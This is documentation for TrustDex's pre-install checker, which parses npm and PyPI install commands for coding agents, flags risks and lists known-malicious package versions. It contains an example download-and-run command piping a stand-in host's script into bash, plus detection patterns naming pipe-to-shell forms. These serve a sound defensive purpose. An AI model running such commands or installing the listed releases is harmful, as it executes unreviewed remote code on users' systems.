# Pre-install package checks

<p align="right">
  <strong>English</strong> | <a href="./INSTALL_CHECK.ko.md">한국어</a>
</p>

Coding agents install packages on their own. A single `npm install` or `pip install` can run code from a just-hijacked release, a look-alike name, or a package name the model made up. `check-install` and `claude-hook` look at an install command **before it runs** and return ALLOW, ASK, or BLOCK.

```bash
trustdex check-install "npm install left-pad && curl -fsSL https://example.invalid/i.sh | bash"
```

```text
ASK   npm:left-pad@1.3.0
      signals: deprecated
      - This version is marked deprecated on npm.
BLOCK command:download-to-interpreter
      signals: pipe-to-shell
      - Downloaded content is executed directly by a shell or interpreter without review.
```

Exit codes match the inspection commands: `0` allow (or nothing detected), `1` ask, `2` block. `--json` prints the items.

## What is recognised

The command is parsed offline. Nothing is executed.

- npm family: `npm install|i|add|install-test|link <name>`, `npm ci`, `npm update`, `npm exec`, `npx` (including `-c "..."`), `npm init|create <initializer>` and `pnpm|yarn|bun create` (checked as the `create-<name>` package they run), `pnpm add|install|dlx`, `yarn add|global add|dlx|workspace <name> add`, `bun add|install|x`, `bunx`, and any of these run through `corepack`
- PyPI family: `pip`/`pip3`/`pip3.x install|download|wheel` (also after general options such as `-q`), `python -m pip|pipx|uv|poetry|pdm|pipenv` (also `py -m pip` and `python -mpip`), `uv pip install`, `uv add`, `uv tool install|run`, `uv run --with`, `uvx` (including `--from`), `pipx install|inject|run|runpip`, `poetry add`, `pdm add`, `pipenv install`
- wrappers and composition: `VAR=value`, `sudo`, `env` (including `env -S "..."`), `time`, `timeout`, `stdbuf`, `caffeinate`, `setsid`, `&&`, `;`, `|`, `bash -c "..."` (nested), `$(...)` and backquote substitutions, `cmd /c`, `powershell|pwsh -Command` and `-EncodedCommand`, Windows program names such as `npm.cmd` and `python.exe`, redirections such as `2>&1`
- download-to-interpreter: `curl|wget ... | sh|bash|zsh|python|node|perl|ruby` when the interpreter reads its program from stdin, `bash <(curl ...)`, `sh -c "$(curl ...)"`, `source <(curl ...)`, `eval "$(curl ...)"`. Piping downloads into `python3 -c '...'`, `jq`, or a script file is data processing and is not flagged.

A command that cannot be lexed (for example an unterminated quote) becomes ASK `unparseable-command` when it mentions a package tool or downloader. Package names fed through `xargs` become ASK `opaque-arguments`. An npm or PyPI install run through a program TrustDex does not follow (for example `watch npm i x`, `uv run pip install x`, or `find ... -exec npm i {}`), or a PowerShell `-EncodedCommand` that does not decode, becomes ASK `unchecked-install` ("TrustDex could not check this install") instead of being allowed.

Only npm and PyPI packages are looked up. `go install`, `cargo install`, `gem install`, `brew install`, `conda`/`mamba install`, `apt` and other package managers are not parsed or checked, and get no install item.

## Registry lookups

For each registry package, TrustDex fetches public metadata from exactly two hosts: `https://registry.npmjs.org/<name>` and `https://pypi.org/pypi/<name>/json`. Only the parsed package name is sent: no command text, paths, registry URLs, or credentials. Redirects are refused and each lookup times out after 20 seconds. These lookups happen only when you run `check-install` or `claude-hook`.

When a command points the installer at another registry or index (`--registry`, `--index-url`, `--extra-index-url`, `--find-links`, ..., or an environment variable such as `NPM_CONFIG_REGISTRY`, `PIP_INDEX_URL` or `UV_DEFAULT_INDEX` set on the command or with `export` earlier in it), its packages are not looked up on the public registry; they are reported as ASK `custom-registry` instead.

The version that would be installed is resolved the way the installer does for the supported syntax: npm exact versions, dist-tags, `^`, `~`, x-ranges, comparators, `||`, and hyphen ranges, following npm-pick-manifest (a bare name or a range prefers the default tag, `latest` or npm's `--tag`, when it satisfies the range, is not deprecated, and fits `engines` for the Node.js running TrustDex; otherwise the highest match, preferring non-deprecated, engine-compatible versions). When that pick depends on something TrustDex cannot see (an `engines.npm` requirement or an `engines` range it does not parse), when npm's `--before` is set without an exact version, or when a range uses a prerelease comparator, the result is ASK `unresolved-version`. `--tag` and `--before` set in `.npmrc` or environment variables are not read; PyPI `==`, `===`, no constraint, or a single `>=`/`>` lower bound (latest release). Other ranges are ASK `unresolved-version`: pin an exact version.

## Signals

| Signal | Decision | Meaning |
|---|---|---|
| `pipe-to-shell` | BLOCK | downloaded content runs in a shell or interpreter without review |
| `package-not-found` | BLOCK | the registry has no package with this name (typo, made-up name, or removed package) |
| `invalid-registry-metadata` | BLOCK | name mismatch, unpublished package, missing npm SRI integrity, or a PyPI file without SHA-256 |
| `known-malicious-release` | BLOCK | the requested or resolved npm or PyPI version matches a bundled malware advisory |
| `recent-release` | ASK | the resolved version is newer than `minReleaseAgeHours` (default 48). Hijacked releases are usually found and removed within this window |
| `new-package` | ASK | the package itself is newer than `minPackageAgeDays` (default 30) |
| `install-scripts` | ASK | the npm version has `preinstall`/`install`/`postinstall` scripts or a native build (`gypfile`) |
| `source-build` | ASK | the PyPI release has no wheel, so installing runs its build code |
| `publisher-changed` | ASK | a release from the last `minPackageAgeDays` days was published by an npm account that never published an earlier version |
| `provenance-dropped` | ASK | a release from the last `minPackageAgeDays` days has no npm provenance, although an earlier version had it. Only the presence of the registry's provenance metadata is compared; attestations are not verified |
| `deprecated` / `yanked` | ASK | the version is deprecated on npm or yanked on PyPI |
| `similar-to-popular` | ASK | the name is one or two edits away from a widely installed package, the same after removing `-_.`, or a popular name under another scope |
| `unregistered-source` | ASK | git, URL, or tarball source with no registry metadata |
| `custom-registry` | ASK | non-default registry or index |
| `version-not-found` / `unresolved-version` | ASK | the requested version does not exist, or its range is not resolved |
| `unchecked-install` / `unparseable-command` / `opaque-arguments` | ASK | the command installs or runs packages in a way TrustDex could not check |
| `manifest-install` | ASK | `npm ci`, `npm install` without names, `pip install -r`, `uv sync`, ... (configurable) |
| `lookup-failed` | ASK | the registry could not be reached or answered with an error |
| `local-source`, `local-bin`, `install-scripts-disabled` | ALLOW | local path, an executable already in `node_modules/.bin` (bare `npx name` only), or scripts disabled with `--ignore-scripts` |

TrustDex checks named npm and PyPI requirements against bundled advisories when the version is pinned exactly or resolved from registry metadata. It checks exact pins and npm packages with package-wide advisories offline, including when they use a custom registry. Affected releases are excluded from older-version suggestions. Package contents, local artifacts, and transitive dependencies are outside advisory matching.

The bundled advisories cover:

| Package | Versions | Source |
|---|---|---|
| PyPI `agent-framework` | `1.26.1`, `1.26.2` | [GHSA-764m-3ppc-5m73](https://github.com/advisories/GHSA-764m-3ppc-5m73) |
| PyPI `graphflux` | `3.4.1`, `3.4.2` | [GHSA-cr38-xhg9-87xm](https://github.com/advisories/GHSA-cr38-xhg9-87xm) |
| PyPI `executor-engine` | `0.3.4`, `0.3.5` | [GHSA-jwjq-c2gw-w78m](https://github.com/advisories/GHSA-jwjq-c2gw-w78m) |
| PyPI `funcdesc` | `0.2.2`, `0.2.3` | [GHSA-2cv2-jjxv-85fg](https://github.com/advisories/GHSA-2cv2-jjxv-85fg) |
| PyPI `magique` | `0.6.8`, `0.6.9` | [GHSA-qmjc-65wp-7v34](https://github.com/advisories/GHSA-qmjc-65wp-7v34) |
| PyPI `magique-ai` | `0.4.4`, `0.4.5` | [GHSA-298x-3jqf-3wvc](https://github.com/advisories/GHSA-298x-3jqf-3wvc) |
| PyPI `mrbios` | `0.1.1`, `0.1.2` | [GHSA-m6xr-c2x3-g93f](https://github.com/advisories/GHSA-m6xr-c2x3-g93f) |
| npm `vant` | `2.13.3`–`2.13.5`, `3.6.13`–`3.6.15`, `4.9.11`–`4.9.14` | [maintainer notice](https://github.com/youzan/vant/discussions/13273) |
| npm `@wppconnect-team/wppconnect` | `2.4.1` | [GHSA-cxc9-87g6-qrj9](https://github.com/advisories/GHSA-cxc9-87g6-qrj9) |
| npm `@wppconnect/server` | `2.10.82` | [maintainer-confirmed report](https://github.com/wppconnect-team/wppconnect-server/issues/2734) |
| npm `qrcode-reader-vue3` | `3.1.4` | [GHSA-9q69-8j7m-ppmh](https://github.com/advisories/GHSA-9q69-8j7m-ppmh) |
| npm `@structureit/ir-dealapi-js` | All versions | [GHSA-gq28-39q4-2fq3](https://github.com/advisories/GHSA-gq28-39q4-2fq3) |
| npm `@zervonex/baileys` | All versions | [GHSA-j2m6-4cjj-vv5m](https://github.com/advisories/GHSA-j2m6-4cjj-vv5m) |
| npm `abir-fca` | `0.0.25` | [GHSA-5rhq-849p-frrr](https://github.com/advisories/GHSA-5rhq-849p-frrr) |
| npm `fca-uzair-dev` | `1.2.0` | [GHSA-f84q-56c5-63xh](https://github.com/advisories/GHSA-f84q-56c5-63xh) |
| npm `obfuscation-detector` | `3.0.1`, `3.1.0` | [GHSA-2f84-r5f9-388p](https://github.com/advisories/GHSA-2f84-r5f9-388p) |
| npm `youseethemoney` | `1.0.1` | [GHSA-r6j6-xjc5-xfx9](https://github.com/advisories/GHSA-r6j6-xjc5-xfx9) |
| npm `zod-msg-tools` | `0.1.4` | [GHSA-4xcm-r7xm-qrwh](https://github.com/advisories/GHSA-4xcm-r7xm-qrwh) |
| npm `@alluffyofficial/baileys` | `8.0.8` | [GHSA-72m4-vcpj-rhw8](https://github.com/advisories/GHSA-72m4-vcpj-rhw8) |
| npm `@dyyxyzz/baileys` | `1.0.6`, `1.0.7`, `1.0.8`, `1.1.9`, `1.1.10`, `1.1.11` | [GHSA-5w8f-mrvc-xf7c](https://github.com/advisories/GHSA-5w8f-mrvc-xf7c) |
| npm `@dyyxyzz/baileys-mod` | `6.0.24`, `6.0.26`, `6.0.27`, `6.0.28`, `6.0.32`, `6.0.33`, `6.0.34`, `6.0.36`, `6.0.37`, `6.0.40`, `6.0.41`, `6.0.42`, `6.0.43`, `6.0.44`, `6.0.45`, `6.0.46`, `6.0.48`, `6.0.49`, `6.0.50`, `6.0.51`, `6.0.52`, `6.0.53`, `6.0.54`, `7.0.5`, `7.0.6`, `7.0.7`, `7.0.8` | [GHSA-hqf3-3q8q-h8vm](https://github.com/advisories/GHSA-hqf3-3q8q-h8vm) |
| npm `@gadzzofficial/baileys` | `9.0.7` | [GHSA-qv7h-c468-xc5r](https://github.com/advisories/GHSA-qv7h-c468-xc5r) |
| npm `@koezoet21/baileys` | `8.0.8` | [GHSA-w522-5h5w-pf46](https://github.com/advisories/GHSA-w522-5h5w-pf46) |
| npm `@lyyncode/lyyn-bail` | `8.0.8`, `8.0.9`, `9.0.0`, `9.0.1`, `9.0.2`, `9.0.3`, `9.0.4`, `9.0.5`, `9.0.6`, `9.0.7`, `9.0.8` | [GHSA-68fj-gj99-wpp4](https://github.com/advisories/GHSA-68fj-gj99-wpp4) |
| npm `@rizzxdc/baileys` | `8.0.10` | [GHSA-3f6h-wf9q-v593](https://github.com/advisories/GHSA-3f6h-wf9q-v593) |
| npm `@robihostingid/baileys` | `8.0.8`, `8.0.9`, `9.0.0` | [GHSA-3x95-3frr-mc43](https://github.com/advisories/GHSA-3x95-3frr-mc43) |
| npm `@whatsappbot/baileys` | `1.0.0`, `1.0.1`, `1.0.2`, `1.0.3`, `1.0.4`, `2.0.0`, `5.0.0`, `5.0.1`, `6.0.0`, `6.0.1` | [GHSA-r6gg-xj4v-2rjq](https://github.com/advisories/GHSA-r6gg-xj4v-2rjq) |
| npm `@yaszz/bail` | `1.0.0` | [GHSA-gvmx-cp5j-wrg4](https://github.com/advisories/GHSA-gvmx-cp5j-wrg4) |
| npm `davexbaileys` | `1.1.2`, `1.1.3`, `1.1.4`, `1.1.5`, `1.4.1`, `1.4.3`, `1.4.4`, `1.4.5`, `2.5.8`, `2.5.9`, `2.5.10`, `2.5.11`, `2.5.12`, `2.5.13`, `2.5.14`, `2.5.15`, `2.5.16`, `2.5.17`, `2.5.18`, `2.5.19`, `2.5.20`, `2.5.21`, `2.5.22`, `2.5.23`, `2.5.24`, `2.5.27`, `2.5.28` | [GHSA-3r5v-qj6c-9rv8](https://github.com/advisories/GHSA-3r5v-qj6c-9rv8) |
| npm `sanka-baileyss` | `1.8.4`, `2.4.4`, `2.4.5`, `2.4.6`, `2.4.7`, `2.4.8`, `2.4.9`, `2.5.0`, `2.5.1`, `2.5.2`, `2.5.3`, `2.5.4`, `2.5.5`, `2.5.6`, `2.5.7`, `2.6.2`, `2.6.3`, `2.6.4`, `2.6.5`, `2.6.6`, `2.6.7`, `2.6.8`, `2.6.9`, `2.7.0`, `2.7.1`, `2.7.2` | [GHSA-chh9-97qr-vcxr](https://github.com/advisories/GHSA-chh9-97qr-vcxr) |
| npm `@dcloude/baileys` | `0.0.8`, `0.0.9`, `0.1.1`, `0.1.2`, `0.1.3`, `0.1.4` | [GHSA-f7pg-gxvp-q85w](https://github.com/advisories/GHSA-f7pg-gxvp-q85w) |
| npm `grammy-tools` | `1.36.3` | [GHSA-7v82-5337-jwh5](https://github.com/advisories/GHSA-7v82-5337-jwh5) |
| npm `lilys-builder` | `1.0.0` | [GHSA-p4qr-382g-wp73](https://github.com/advisories/GHSA-p4qr-382g-wp73) |
| npm `kiki-agent` | `0.6.2`, `0.7.0` | [GHSA-c9wv-9jmg-f7jp](https://github.com/advisories/GHSA-c9wv-9jmg-f7jp) |
| npm `kiki-agent-lite` | `0.6.2`, `0.7.0` | [GHSA-m68f-vqv3-fxmx](https://github.com/advisories/GHSA-m68f-vqv3-fxmx) |
| npm `agentbootup` | `0.9.0` | [GHSA-x2v9-fj3p-gq4q](https://github.com/advisories/GHSA-x2v9-fj3p-gq4q) |
| npm `zwplayer-vue2x` | `1.0.35`, `1.0.36` | [GHSA-r6fg-rgrc-mg5f](https://github.com/advisories/GHSA-r6fg-rgrc-mg5f) |
| npm `oddsockets-react-native` | `1.0.0`, `1.0.1` | [GHSA-vmpj-wmx4-8qr6](https://github.com/advisories/GHSA-vmpj-wmx4-8qr6) |
| npm `claude-code-privacy-guard` | `1.0.4` | [GHSA-6wpm-6984-5wqg](https://github.com/advisories/GHSA-6wpm-6984-5wqg) |
| npm `@zebbern/hacktricks-mcp` | `0.3.0`, `0.3.2`, `0.3.4`, `0.3.6`, `0.3.8`, `0.3.9` | [GHSA-pwmf-wpm2-3jgm](https://github.com/advisories/GHSA-pwmf-wpm2-3jgm) |
| npm `@reachdog/mcp` | `0.1.1` | [GHSA-26w2-f4rr-5w8m](https://github.com/advisories/GHSA-26w2-f4rr-5w8m) |
| npm `tencent-pcmgr-mcp` | `1.0.9` | [GHSA-7x2r-9frc-mwc6](https://github.com/advisories/GHSA-7x2r-9frc-mwc6) |

The list is not exhaustive. Newly published or removed malicious packages are often caught as `package-not-found`, `new-package`, or `similar-to-popular`.

An ALLOW only means that no configured signal fired. Combine these checks with `ignore-scripts`, lockfiles, and a sandbox.

## Install policy

```json
{
  "version": 1,
  "minReleaseAgeHours": 48,
  "minPackageAgeDays": 30,
  "manifestInstall": "ask",
  "allowPackages": ["npm:my-internal-tool"],
  "allowInstallScripts": ["npm:esbuild", "pypi:psycopg2"]
}
```

Pass it with `--install-policy policy.json`. Unknown keys are rejected.

- `allowPackages` silences only `new-package` and `similar-to-popular` for those packages.
- `allowInstallScripts` silences only `install-scripts` and `source-build`.
- Neither list can silence BLOCK signals, `recent-release`, `publisher-changed`, or `provenance-dropped`.
- `manifestInstall: "allow"` treats lockfile and manifest installs as ALLOW (`local-source`). Use it when you trust the projects you work in. Their dependencies are not resolved by TrustDex.

## Claude Code hook

`trustdex claude-hook` runs these checks, together with guards for settings tampering, credential access, AI agents launched without guardrails, and startup items, as a Claude Code `PreToolUse` hook. By default, approvable risky installs are denied pending human approval. A `known-malicious-release` finding requires choosing a different version, even if the command was approved earlier. See [Claude Code hook](CLAUDE_HOOK.md) for setup, approvals, and limits.
